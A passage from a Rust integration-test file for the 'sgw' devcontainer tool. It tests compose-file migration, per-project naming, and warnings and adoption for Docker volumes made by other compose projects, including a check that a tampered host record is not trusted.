        "      .devcontainer/docker-compose.yml stays an edit of sgw's file, and what waits for it stays too: take what is NOT moved (--take-mine above)",
    ] {
        assert!(stdout.contains(want), "missing {want:?} in {stdout}");
    }
    assert!(
        stdout
            .find("To keep yours: sgw update --migrate --take-mine services.sekimore-gw.ports")
            .unwrap()
            < stdout
                .find(".devcontainer/docker-compose.yml stays an edit")
                .unwrap(),
        "{stdout}"
    );
    let take = [
        "update",
        "--migrate",
        "--take-mine",
        "services.sekimore-gw.ports",
        "--apply",
    ];
    let (code, stdout, stderr) = real_cmd(&f, &docker, &take);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("docker compose config: the settings are the same"),
        "{stdout}"
    );
    assert!(dc.join("Dockerfile.local").is_file(), "{stdout}");
    let local = std::fs::read_to_string(dc.join("compose.local.yml")).unwrap();
    assert!(
        local.contains("    ports: !override\n    - 8090:8080\n"),
        "{local}"
    );
    assert!(!local.contains("volumes: !override"), "{local}");
    assert!(local.contains("    - ./extra:/extra:ro\n"), "{local}");
    assert!(
        local.contains("    - ./squid-mine:/etc/squid/templates:ro\n"),
        "{local}"
    );
    let v = real_config(&docker, &dc);
    let gw = mounts(&v, "sekimore-gw");
    for (svc, target) in RELAY_MOUNTS {
        let list = if *svc == "dev" {
            mounts(&v, "dev")
        } else {
            gw.clone()
        };
        assert!(list.iter().any(|(t, _)| t == target), "{svc} {target}: {v}");
    }
    assert!(gw.iter().any(|(t, _)| t == "/extra"), "{gw:?}");
    assert!(
        gw.iter()
            .any(|(t, s)| t == "/etc/squid/templates" && s.ends_with("/squid-mine")),
        "{gw:?}"
    );
    assert_eq!(
        v["services"]["sekimore-gw"]["ports"],
        serde_json::json!([{"mode":"ingress","target":8080,"published":"8090","protocol":"tcp"}])
    );
    assert_eq!(
        v["services"]["dev"]["build"]["dockerfile"],
        "Dockerfile.local"
    );
}

/// #878: a compose.local.yml with mounts of its own keeps them beside the moved ones; one with
/// its mounts tagged (`!override`) would lose them, and stops `--apply`.
#[test]
fn migrate_moves_mounts_beside_the_local_file_s_own() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    init_here(&f);
    edit_compose(
        &f,
        "      - ..:/workspace:cached\n",
        "      - ..:/workspace:cached\n      - ../data:/data:ro\n",
    );
    let dc = f.project.join(".devcontainer");
    std::fs::write(
        dc.join("compose.local.yml"),
        "services:\n  dev:\n    volumes:\n      - ./mine:/mine\n",
    )
    .unwrap();
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate", "--apply"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("docker compose config: the settings are the same with the moved files"),
        "{stdout}"
    );
    let local = std::fs::read_to_string(dc.join("compose.local.yml")).unwrap();
    assert!(
        local.contains("    volumes:\n    - ./mine:/mine\n    - ../data:/data:ro\n"),
        "{local}"
    );
    let dev = mounts(&real_config(&docker, &dc), "dev");
    for target in ["/mine", "/data", "/workspace", "/home/vscode/.ssh/sekimore"] {
        assert!(dev.iter().any(|(t, _)| t == target), "{target}: {dev:?}");
    }

    // the same with the local file's mounts tagged: nothing is written
    let f = fixture();
    init_here(&f);
    edit_compose(
        &f,
        "      - ..:/workspace:cached\n",
        "      - ..:/workspace:cached\n      - ../data:/data:ro\n",
    );
    let dc = f.project.join(".devcontainer");
    let tagged = "services:\n  dev:\n    volumes: !override\n      - ./mine:/mine\n";
    std::fs::write(dc.join("compose.local.yml"), tagged).unwrap();
    let compose = std::fs::read_to_string(dc.join("docker-compose.yml")).unwrap();
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate", "--apply"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains(
            ".devcontainer/compose.local.yml: services.dev.volumes is written there with a tag"
        ),
        "{stderr}"
    );
    assert_eq!(
        std::fs::read_to_string(dc.join("compose.local.yml")).unwrap(),
        tagged
    );
    assert_eq!(
        std::fs::read_to_string(dc.join("docker-compose.yml")).unwrap(),
        compose
    );
}

/// #878: a mount of compose.local.yml's own at the target of a moved one would be replaced by
/// it: `--apply` stops and writes nothing.
#[test]
fn migrate_stops_on_a_local_mount_at_a_moved_target() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    init_here(&f);
    edit_compose(
        &f,
        "      - ..:/workspace:cached\n",
        "      - ..:/workspace:cached\n      - ../data:/data:ro\n",
    );
    let dc = f.project.join(".devcontainer");
    let local = "services:\n  dev:\n    volumes:\n      - ./mine:/data/\n";
    std::fs::write(dc.join("compose.local.yml"), local).unwrap();
    let before = project_files(&f);
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate", "--apply"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains(
            ".devcontainer/compose.local.yml: services.dev.volumes has a mount at /data already"
        ),
        "{stderr}"
    );
    assert_eq!(project_files(&f), before);
}

/// #878: a volume of sgw's whose mount the project removed, and whose definition it changed
/// (named as the gateway's data): the mount comes back with sgw's file, and with the moved
/// name it would mount the gateway's data in dev. The comparison sees it: `--apply` stops.
#[test]
fn migrate_stops_on_a_changed_volume_of_a_mount_that_comes_back() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    written_by_031(
        &f,
        &COMPOSE_031
            .replace("      - docker-store:/var/lib/docker\n", "")
            .replace(
                "    name: docker-store-${DEVCONTAINER_ID}\n",
                "    name: gateway-data-${DEVCONTAINER_ID}\n",
            ),
    );
    let before = project_files(&f);
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate", "--apply"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("Move these by hand:\n  volumes.docker-store"),
        "{stderr}"
    );
    assert_eq!(project_files(&f), before);
}

/// #878: dev's mounts moved from both compose files, read by target in one and as a list in
/// the other (a target only Compose reads), would not merge: `--apply` stops.
#[test]
fn migrate_stops_when_the_two_files_mounts_are_read_differently() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    written_by_031(
        &f,
        &COMPOSE_031.replace(
            "      - ..:/workspace:cached\n",
            "      - ..:/workspace:cached\n      - ../data:/data:ro\n",
        ),
    );
    let dc = f.project.join(".devcontainer");
    let relay = RELAY_031.replace(
        "      - sekimore-signing:/run/sekimore\n    environment:\n      # Read by",
        "      - sekimore-signing:/run/sekimore\n      - ../more:${MORE_AT:-/more}\n    environment:\n      # Read by",
    );
    assert_ne!(relay, RELAY_031);
    std::fs::write(dc.join("docker-compose.relay.yml"), relay).unwrap();
    let before = project_files(&f);
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate", "--apply"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("services.dev.volumes: the mounts moved from the two compose files are read differently"),
        "{stdout}{stderr}"
    );
    assert_eq!(project_files(&f), before);
}

/// #878 (b): without .devcontainer/.env, `--apply` says so in one line, not Compose's warnings
/// of DEVCONTAINER_ID unset, and writes nothing.
#[test]
fn migrate_apply_without_the_env_file_says_so_first() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    written_by_031(
        &f,
        &COMPOSE_031.replace("    dns:\n      - 127.0.0.1\n", ""),
    );
    let dc = f.project.join(".devcontainer");
    std::fs::remove_file(dc.join(".env")).unwrap();
    let before = project_files(&f);
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate", "--apply"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(
        stderr.starts_with(
            ".devcontainer/.env is missing: docker compose cannot read the project's files \
             without it (DEVCONTAINER_ID). Put it back (sgw init writes it), then run this again\n"
        ),
        "{stderr}"
    );
    assert!(!stderr.contains("variable is not set"), "{stderr}");
    assert_eq!(project_files(&f), before);
}

/// #776: `init` names each project after its directory, made into what a volume name may end in,
/// or as `--name` says; never the samples' old name, which every project shared with its volumes.
#[test]
fn init_gives_each_project_a_name_of_its_own() {
    let f = fixture();
    let init = |dir: &Path, extra: &[&str]| {
        let mut args = vec!["init"];
        args.extend(extra);
        args.push(dir.to_str().unwrap());
        sgw(&f, &args).output().unwrap()
    };
    let env_id = |dir: &Path| {
        std::fs::read_to_string(dir.join(".devcontainer/.env"))
            .unwrap()
            .lines()
            .filter_map(|l| l.strip_prefix("DEVCONTAINER_ID="))
            .map(str::to_string)
            .collect::<Vec<_>>()
    };
    let relay_name = |dir: &Path| {
        let c = std::fs::read_to_string(dir.join(".devcontainer/config/config.yml")).unwrap();
        let at = c.find("  project:\n    name: ").unwrap() + "  project:\n    name: ".len();
        let line = c[at..].lines().next().unwrap();
        line.strip_prefix('"')
            .and_then(|l| l.strip_suffix('"'))
            .unwrap_or_else(|| panic!("quoted: {line}"))
            .to_string()
    };
    let mut names = Vec::new();
    for (dir, want) in [
        ("first", "first"),
        ("second", "second"),
        ("My Project.v2", "my-project.v2"),
        ("案件 Web", "web"),
    ] {
        let dir = f._tmp.path().join(dir);
        let out = init(&dir, &[]);
        assert!(
            out.status.success(),
            "{}",
            String::from_utf8_lossy(&out.stderr)
        );
        let stdout = String::from_utf8_lossy(&out.stdout);
        assert!(
            stdout.contains(&format!("project name: {want} (DEVCONTAINER_ID")),
            "{stdout}"
        );
        assert_eq!(env_id(&dir), [want], "one DEVCONTAINER_ID, the directory's");
        assert_eq!(relay_name(&dir), want);
        names.push(want.to_string());
    }
    // a name with nothing of the directory's left: unique by the path
    let ja = f._tmp.path().join("案件");
    assert!(init(&ja, &[]).status.success());
    let [id] = &env_id(&ja)[..] else {
        panic!("{:?}", env_id(&ja))
    };
    assert!(
        id.starts_with("project-") && id.len() == "project-".len() + 8,
        "{id}"
    );
    names.push(id.clone());
    // --name, as given
    let named = f._tmp.path().join("named");
    assert!(init(&named, &["--name", "Client-A.app"]).status.success());
    assert_eq!(env_id(&named), ["Client-A.app"]);
    assert_eq!(relay_name(&named), "Client-A.app");
    names.push("Client-A.app".into());
    let mut distinct = names.clone();
    distinct.sort();
    distinct.dedup();
    assert_eq!(distinct.len(), names.len(), "{names:?}");
    // the volumes are named by DEVCONTAINER_ID, and nothing init wrote names the sample project
    let compose = std::fs::read_to_string(named.join(".devcontainer/docker-compose.yml")).unwrap();
    assert!(
        compose.contains(
            "name: gateway-data-${DEVCONTAINER_ID:?set DEVCONTAINER_ID in .devcontainer/.env (sgw init writes it)}"
        ),
        "{compose}"
    );
    for p in [
        ".devcontainer/.env",
        ".devcontainer/.env.sample",
        ".devcontainer/devcontainer.json",
        ".devcontainer/docker-compose.yml",
        ".devcontainer/docker-compose.relay.yml",
        ".devcontainer/scripts/post-create.sh",
        ".devcontainer/zsh-config/rc.d/99-splash.zsh",
        ".devcontainer/config/config.yml",
    ] {
        let text = std::fs::read_to_string(named.join(p)).unwrap();
        assert!(!text.contains("sgw-sample"), "{p}: {text}");
    }
    // a name a volume cannot end in, and the sample's, are refused before anything is written
    for bad in ["my app", "_x", "sgw-sample"] {
        let dir = f._tmp.path().join(format!("bad-{}", bad.len()));
        let out = init(&dir, &["--name", bad]);
        assert!(!out.status.success(), "{bad}");
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(stderr.contains(&format!("--name {bad}")), "{stderr}");
        assert!(!dir.join(".devcontainer").exists(), "{bad}");
    }
}

/// #776: a project made before keeps its name, the sample's included: `init --force` keeps its
/// .env (and says a --name was not applied), `update --apply` never writes .env, so its volumes
/// keep their names.
#[test]
fn an_existing_project_keeps_its_name() {
    let f = fixture();
    let dir = f._tmp.path().join("old");
    assert!(sgw(&f, &["init", dir.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    let env = dir.join(".devcontainer/.env");
    let old = "TZ=Asia/Tokyo\nDEVCONTAINER_ID=sgw-sample\n";
    std::fs::write(&env, old).unwrap();
    let out = sgw(
        &f,
        &["init", "--force", "--name", "fresh", dir.to_str().unwrap()],
    )
    .output()
    .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(
        stdout.contains("project name: sgw-sample (kept"),
        "{stdout}"
    );
    assert!(stderr.contains("--name fresh was not applied"), "{stderr}");
    assert_eq!(std::fs::read_to_string(&env).unwrap(), old);
    let out = sgw(&f, &["update", "--apply", "--offline", "--yes"])
        .current_dir(&dir)
        .env("FAKE_WD", dir.join(".devcontainer"))
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert_eq!(std::fs::read_to_string(&env).unwrap(), old);
    let sample = std::fs::read_to_string(dir.join(".devcontainer/.env.sample")).unwrap();
    assert!(sample.contains("\nDEVCONTAINER_ID=\n"), "{sample}");
}

/// #776: a volume of the gateway's or dev's that another compose project made is a warning in
/// `verify` and after `sgw check`; one of this stack's, one made without labels, or one docker
/// cannot find say nothing. The labels' and the mounts' shapes are Docker 29's.
#[test]
fn verify_and_check_warn_on_a_volume_another_project_made() {
    let f = fixture();
    let mounts = r#"[{"Type":"volume","Name":"gateway-data-app","Source":"/var/lib/docker/volumes/gateway-data-app/_data","Destination":"/data","Driver":"local","Mode":"z","RW":true,"Propagation":""},{"Type":"volume","Name":"docker-store-app","Source":"/var/lib/docker/volumes/docker-store-app/_data","Destination":"/var/lib/docker","Driver":"local","Mode":"z","RW":true,"Propagation":""},{"Type":"bind","Source":"/tmp","Destination":"/host","Mode":"","RW":true,"Propagation":"rprivate"}]"#;
    let title =
        "host: the project's named volumes are its own, shared with no other project (#776)";
    let verify = |envs: &[(&str, &str)]| {
        let mut c = sgw(&f, &["verify"]);
        c.env("FAKE_MOUNTS", mounts);
        for (k, v) in envs {
            c.env(k, v);
        }
        let stdout = String::from_utf8_lossy(&c.output().unwrap().stdout).into_owned();
        let block: Vec<String> = stdout
            .lines()
            .skip_while(|l| *l != format!("== {title}"))
            .take_while(|l| !l.is_empty())
            .map(str::to_string)
            .collect();
        (stdout, block)
    };
    let (stdout, block) = verify(&[("FAKE_SHARED", "gateway-data-app")]);
    assert_eq!(
        block,
        [
            format!("== {title}"),
            "WARN: volumes of this project (proj_devcontainer) that another compose project made:".to_string(),
            "  gateway-data-app (made by other_devcontainer; it holds the gateway's data)".to_string(),
            "If this project's directory was renamed since, volumes no other project's containers mount are its own: sgw volumes adopt records that on this host, and check and verify then say nothing of them unless their owner changes".to_string(),
        ],
        "{stdout}"
    );
    let (stdout, block) = verify(&[("FAKE_SHARED", "docker-store-app")]);
    assert_eq!(block.len(), 4, "{stdout}");
    assert_eq!(
        block[2], "  docker-store-app (made by other_devcontainer)",
        "{stdout}"
    );
    // this stack's own, none of compose's, and one gone: the item passes, on one line
    for envs in [
        &[][..],
        &[("FAKE_UNLABELLED", "gateway-data-app docker-store-app")],
        &[
            ("FAKE_GONE", "gateway-data-app"),
            ("FAKE_UNLABELLED", "docker-store-app"),
        ],
    ] {
        let (stdout, block) = verify(envs);
        assert!(block.is_empty(), "{envs:?}: {stdout}");
        assert!(
            stdout.lines().any(|l| l == format!("OK   {title}")),
            "{envs:?}: {stdout}"
        );
    }
    // sgw check: after the relay's own output, on stderr, and the relay's exit code kept
    let out = sgw(&f, &["check"])
        .env("FAKE_MOUNTS", mounts)
        .env("FAKE_SHARED", "gateway-data-app")
        .output()
        .unwrap();
    assert!(out.status.success());
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(
        stderr.contains("WARN: volumes of this project (proj_devcontainer) that another compose project made:\n  gateway-data-app (made by other_devcontainer; it holds the gateway's data)\n"),
        "{stderr}"
    );
    assert!(!String::from_utf8_lossy(&out.stdout).contains("gateway-data-app"));
    let out = sgw(&f, &["check"])
        .env("FAKE_MOUNTS", mounts)
        .output()
        .unwrap();
    assert!(!String::from_utf8_lossy(&out.stderr).contains("WARN"));
}

/// #806: a project whose directory was renamed: its three volumes carry the old compose project.
/// One warning lists them all; `sgw volumes adopt` (only with `--approve` for exactly these,
/// without a terminal) records them on the host, after which check and verify say nothing of
/// them; a new label, or another project's containers mounting one, is said again.
#[test]
fn foreign_volumes_are_one_warning_and_quiet_once_adopted_until_they_change() {
    let f = fixture();
    let vol = |name: &str, at: &str| {
        format!(
            r#"{{"Type":"volume","Name":"{name}","Source":"/var/lib/docker/volumes/{name}/_data","Destination":"{at}","Driver":"local","Mode":"z","RW":true,"Propagation":""}}"#
        )
    };
    let mounts = format!(
        "[{},{},{}]",
        vol("gateway-data-app", "/data"),
        vol("pnpm-store-app", "/pnpm"),
        vol("claude-code-config-app", "/home/vscode/.claude")
    );
    let three = "gateway-data-app pnpm-store-app claude-code-config-app";
    let run = |args: &[&str], envs: &[(&str, &str)]| {
        let mut c = sgw(&f, args);
        c.env("FAKE_MOUNTS", &mounts).env("FAKE_SHARED", three);
        for (k, v) in envs {
            c.env(k, v);
        }
        let out = c.output().unwrap();
        let (stdout, stderr) = text(&out);
        (out.status.code(), stdout, stderr)
    };
    let warns = |s: &str| s.lines().filter(|l| l.contains("WARN:")).count();
    let title =
        "host: the project's named volumes are its own, shared with no other project (#776)";
    let item = |stdout: &str| -> Vec<String> {
        stdout
            .lines()
            .skip_while(|l| !l.ends_with(title))
            .take_while(|l| !l.is_empty())
            .map(str::to_string)
            .collect()
    };

    // three volumes: one warning, each listed once, adopt offered, #791 not named
    let (_, _, stderr) = run(&["check"], &[]);
    assert_eq!(warns(&stderr), 1, "{stderr}");
    for v in three.split(' ') {
        assert_eq!(
            stderr
                .matches(&format!("  {v} (made by other_devcontainer"))
                .count(),
            1,
            "{stderr}"
        );
    }
    assert!(stderr.contains("sgw volumes adopt"), "{stderr}");
    assert!(!stderr.contains("#791"), "{stderr}");
    let (_, stdout, _) = run(&["verify"], &[]);
    let block = item(&stdout);
    assert_eq!(warns(&block.join("\n")), 1, "{stdout}");
    assert_eq!(block.len(), 6, "{stdout}");

    // no terminal, no --approve: nothing recorded, and the step to take
    let (code, _, stderr) = run(&["volumes", "adopt"], &[]);
    assert_eq!(code, Some(1), "{stderr}");
    assert!(
        stderr.contains("Nothing was done. Adopt them with: sgw volumes adopt --approve "),
        "{stderr}"
    );
    let at = stderr.find("--approve ").unwrap() + "--approve ".len();
    let hash = stderr[at..].split_whitespace().next().unwrap().to_string();
    assert_eq!(warns(&run(&["check"], &[]).2), 1);
    // another hash: refused
    let (code, _, stderr) = run(&["volumes", "adopt", "--approve", &"0".repeat(24)], &[]);
    assert_eq!(code, Some(1), "{stderr}");
    assert!(stderr.contains("is not these volumes"), "{stderr}");
    assert_eq!(warns(&run(&["check"], &[]).2), 1);

    // adopted: check and verify quiet
    let (code, stdout, stderr) = run(&["volumes", "adopt", "--approve", &hash], &[]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(stdout.contains("Adopted 3 volume(s)"), "{stdout}");
    // kept in the host's record, never in the project
    let record = std::fs::read_dir(f._tmp.path().join("host-config/sgw/projects"))
        .unwrap()
        .flatten()
        .map(|e| std::fs::read_to_string(e.path()).unwrap())
        .find(|t| t.contains("adopted_volumes"))
        .expect("a record with the adopted volumes");
    assert!(
        record.contains("\"pnpm-store-app\": \"other_devcontainer\""),
        "{record}"
    );
    let (code, _, stderr) = run(&["check"], &[]);
    assert_eq!(code, Some(0));
    assert_eq!(warns(&stderr), 0, "{stderr}");
    let (_, stdout, _) = run(&["verify"], &[]);
    assert!(
        stdout.contains(&format!("OK   {title}")) || item(&stdout).is_empty(),
        "{stdout}"
    );
    assert!(
        !item(&stdout).iter().any(|l| l.contains("WARN")),
        "{stdout}"
    );
    // a second adopt has nothing to do
    let (code, stdout, _) = run(&["volumes", "adopt"], &[]);
    assert_eq!(code, Some(0));
    assert!(stdout.contains("No volume to adopt"), "{stdout}");

    // their label changes: said again
    let (_, _, stderr) = run(&["check"], &[("FAKE_SHARED_OWNER", "third_devcontainer")]);
    assert_eq!(warns(&stderr), 1, "{stderr}");
    assert_eq!(
        stderr.matches("(made by third_devcontainer").count(),
        3,
        "{stderr}"
    );

    // the same label, and another project's containers mount one: said, with #791, and that one
    // cannot be adopted
    let users = [("FAKE_USERS", "pnpm-store-app=other_devcontainer")];
    let (_, _, stderr) = run(&["check"], &users);
    assert_eq!(warns(&stderr), 1, "{stderr}");
    assert!(
        stderr.contains("  pnpm-store-app (made by other_devcontainer; containers of other_devcontainer mount it)"),
        "{stderr}"
    );
    assert!(!stderr.contains("gateway-data-app"), "{stderr}");
    assert!(stderr.contains("sekimore-gw #791"), "{stderr}");
    assert!(!stderr.contains("sgw volumes adopt records"), "{stderr}");
    // the command that clears left-over containers, with the real project, never -v
    assert!(
        stderr.contains(
            "(docker compose -p other_devcontainer down; never -v), then run sgw volumes adopt"
        ),
        "{stderr}"
    );
    let (code, stdout, stderr) = run(&["volumes", "adopt"], &users);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("Not adopted, other compose projects' containers mount them: pnpm-store-app. If those containers are left over from this project's old directory name, remove them, not the volumes (docker compose -p other_devcontainer down; never -v)"),
        "{stderr}"
    );
    assert!(!stdout.contains("No volume to adopt"), "{stdout}");

    // docker cannot say who mounts them: adopted or not, they are said, and none is adopted
    let fail = [("FAKE_USERS_FAIL", "1")];
    let (_, _, stderr) = run(&["check"], &fail);
    assert_eq!(warns(&stderr), 1, "{stderr}");
    assert_eq!(
        stderr
            .matches("; docker could not say which containers mount it)")
            .count(),
        3,
        "{stderr}"
    );
    assert!(!stderr.contains("sgw volumes adopt records"), "{stderr}");
    let (code, stdout, stderr) = run(&["volumes", "adopt"], &fail);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("Not adopted, docker could not say which containers mount them: "),
        "{stderr}"
    );

    // another project (another root) on the same volumes: this project's adoption is not its
    let other = f._tmp.path().join("other");
    std::fs::create_dir_all(other.join(".devcontainer")).unwrap();
    std::fs::copy(
        f.project.join(".devcontainer/docker-compose.yml"),
        other.join(".devcontainer/docker-compose.yml"),
    )
    .unwrap();
    let (_, _, stderr) = run(
        &["--project", other.to_str().unwrap(), "check"],
        &[("FAKE_WD", other.join(".devcontainer").to_str().unwrap())],
    );
    assert_eq!(warns(&stderr), 1, "{stderr}");
    assert!(stderr.contains("sgw volumes adopt records"), "{stderr}");

    // a record that is not one sgw signed: nothing adopted in it is believed, check says so, and
    // adopt refuses before it asks anything
    let dir = f._tmp.path().join("host-config/sgw/projects");
    let path = std::fs::read_dir(&dir)
        .unwrap()
        .flatten()
        .map(|e| e.path())
        .find(|p| {
            std::fs::read_to_string(p)
                .unwrap()
                .contains("adopted_volumes")
        })
        .unwrap();
    let text = std::fs::read_to_string(&path).unwrap();
    std::fs::write(
        &path,
        text.replace("other_devcontainer", "forged_devcontainer"),
    )
    .unwrap();
    let (_, _, stderr) = run(&["check"], &[]);
    assert_eq!(warns(&stderr), 1, "{stderr}");
    assert!(
        stderr.contains("This host's record of the project is not one sgw signed"),
        "{stderr}"
    );
    let (code, stdout, stderr) = run(&["volumes", "adopt", "--approve", &hash], &[]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("is not one sgw signed: nothing was adopted"),
        "{stderr}"
    );
    assert!(!stdout.contains("Volumes of "), "nothing asked: {stdout}");
}

/// #806: on a terminal, adopt shows the volumes and asks; n records nothing, y records them.
#[test]
fn volumes_adopt_asks_on_a_terminal() {
    let f = fixture();
    let mounts = r#"[{"Type":"volume","Name":"pnpm-store-app","Source":"/var/lib/docker/volumes/pnpm-store-app/_data","Destination":"/pnpm","Driver":"local","Mode":"z","RW":true,"Propagation":""}]"#;
    let cmd = |args: &[&str]| {
        let mut c = sgw(&f, args);
        c.env("FAKE_MOUNTS", mounts)
            .env("FAKE_SHARED", "pnpm-store-app");
        c
    };
    let (shown, stderr, code) = in_terminal(cmd(&["volumes", "adopt"]), "n\n");
    assert_eq!(code, Some(1), "{shown}{stderr}");
    assert!(
        shown.contains("  pnpm-store-app (other_devcontainer)"),
        "{shown}"
    );
    assert!(shown.contains("Adopt them? [y/N]"), "{shown}");
    assert!(
        stderr.contains("Not adopted: nothing was done."),
        "{stderr}"
    );
    let out = cmd(&["check"]).output().unwrap();
    assert!(text(&out).1.contains("WARN:"));
    let (shown, stderr, code) = in_terminal(cmd(&["volumes", "adopt"]), "y\n");
    assert_eq!(code, Some(0), "{shown}{stderr}");
    assert!(shown.contains("Adopted 1 volume(s)"), "{shown}");
    let out = cmd(&["check"]).output().unwrap();
    assert!(!text(&out).1.contains("WARN:"), "{}", text(&out).1);
}

/// #776: `sgw init .` names the project after the directory it is run in, and the name is not
/// pinned until the first start: changed in .env before it, sgw's files are read with the new one.
/// A project this host has started keeps the id it recorded: a new .env (dev can delete the old
/// one) gets that id, not a derived one or --name, so it cannot move the gateway onto another
/// project's volumes (#741).
#[test]
fn init_in_place_names_the_project_and_a_started_one_keeps_its_recorded_id() {
    let f = fixture();
    let env = f.project.join(".devcontainer/.env");
    let recreate = || {
        fresh_log(&f);
        sgw(&f, &["recreate", "--no-unlock"]).output().unwrap();
        log(&f)
    };
    let out = sgw(&f, &["init", "--force", "."]).output().unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        stdout.contains("project name: proj (DEVCONTAINER_ID"),
        "{stdout}"
    );
    let text = std::fs::read_to_string(&env).unwrap();
    assert!(text.contains("\nDEVCONTAINER_ID=proj\n"), "{text}");
    // renamed before the first start: that is the one recorded
    std::fs::write(
        &env,
        text.replace("DEVCONTAINER_ID=proj", "DEVCONTAINER_ID=renamed"),
    )
    .unwrap();
    let first = recreate();
    assert!(
        first.contains("BASEENV: DEVCONTAINER_ID=renamed \n"),
        "{first}"
    );
    // and kept from then on, .env changed
    std::fs::write(&env, "DEVCONTAINER_ID=other-project\n").unwrap();
    assert!(recreate().contains("BASEENV: DEVCONTAINER_ID=renamed \n"));
    // .env deleted, then init --force (with --name): the new .env gets the recorded id
    std::fs::remove_file(&env).unwrap();
    let out = sgw(&f, &["init", "--force", "--name", "fresh", "."])
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(
        stdout.contains("project name: renamed (kept: this host started the project with it"),
        "{stdout}"
    );
    assert!(stderr.contains("--name fresh was not applied"), "{stderr}");
    let text = std::fs::read_to_string(&env).unwrap();
    assert!(text.contains("\nDEVCONTAINER_ID=renamed\n"), "{text}");
    // the record is not reset: another id written into it now is still not believed
    std::fs::write(&env, "DEVCONTAINER_ID=other-project\n").unwrap();
    assert!(recreate().contains("BASEENV: DEVCONTAINER_ID=renamed \n"));
}

/// #776: an existing .env with the samples' old name is kept, with a warning that it may share
/// volumes with other projects.
#[test]
fn init_over_a_project_with_the_sample_name_warns() {
    let f = fixture();
    let env = f.project.join(".devcontainer/.env");
    std::fs::write(&env, "DEVCONTAINER_ID=sgw-sample\n").unwrap();
    let out = sgw(&f, &["init", "--force", "."]).output().unwrap();
    assert!(out.status.success());
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(
        stderr.contains("the project's DEVCONTAINER_ID is sgw-sample, the name the samples used"),
        "{stderr}"
    );
    assert_eq!(
        std::fs::read_to_string(&env).unwrap(),
        "DEVCONTAINER_ID=sgw-sample\n"
    );
    // a name of its own: no warning
    std::fs::write(&env, "DEVCONTAINER_ID=mine\n").unwrap();
    let out = sgw(&f, &["init", "--force", "."]).output().unwrap();
    assert!(!String::from_utf8_lossy(&out.stderr).contains("the samples used"));
}

/// #776: `init` refuses a name another project on this host has: one the host recorded for
/// another directory (the same directory name elsewhere, whose compose project is named alike
/// too), or one whose gateway data volume another compose project made. The project's own volume,
/// left from before, and `--name` pass.
#[test]
fn init_refuses_a_name_another_project_on_the_host_has() {
    let f = fixture();
    let init = |dir: &Path, extra: &[&str], envs: &[(&str, &str)]| {
        let mut args = vec!["init"];
        args.extend(extra);
        args.push(dir.to_str().unwrap());
        let mut c = sgw(&f, &args);
        for (k, v) in envs {
            c.env(k, v);
        }
        c.output().unwrap()
    };
    // the fixture's project, named proj and started on this host: the host records its name
    let out = init(&f.project, &["--force"], &[]);
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    fresh_log(&f);
    sgw(&f, &["recreate", "--no-unlock"]).output().unwrap();
    assert!(
        log(&f).contains("BASEENV: DEVCONTAINER_ID=proj \n"),
        "{}",
        log(&f)
    );
    // another directory named proj
    let twin = f._tmp.path().join("elsewhere/proj");
    let out = init(&twin, &[], &[]);
    assert!(!out.status.success());
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(
        stderr.contains(&format!(
            "the name proj is this host's project at {}",
            f.project.canonicalize().unwrap().display()
        )) && stderr.contains("--name"),
        "{stderr}"
    );
    assert!(!twin.join(".devcontainer").exists());
    let out = init(&twin, &["--name", "proj-two"], &[]);
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    // a gateway data volume another compose project made
    let web = f._tmp.path().join("web");
    let shared = [
        ("FAKE_VOLUMES_EXIST", "1"),
        ("FAKE_SHARED", "gateway-data-web"),
    ];
    let out = init(&web, &[], &shared);
    assert!(!out.status.success());
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(
        stderr.contains(
            "the name web is taken: the volume gateway-data-web on this host was made by compose project other_devcontainer"
        ),
        "{stderr}"
    );
    assert!(!web.join(".devcontainer").exists());
    // made by none of compose's: not another project's
    let out = init(
        &web,
        &[],
        &[
            ("FAKE_VOLUMES_EXIST", "1"),
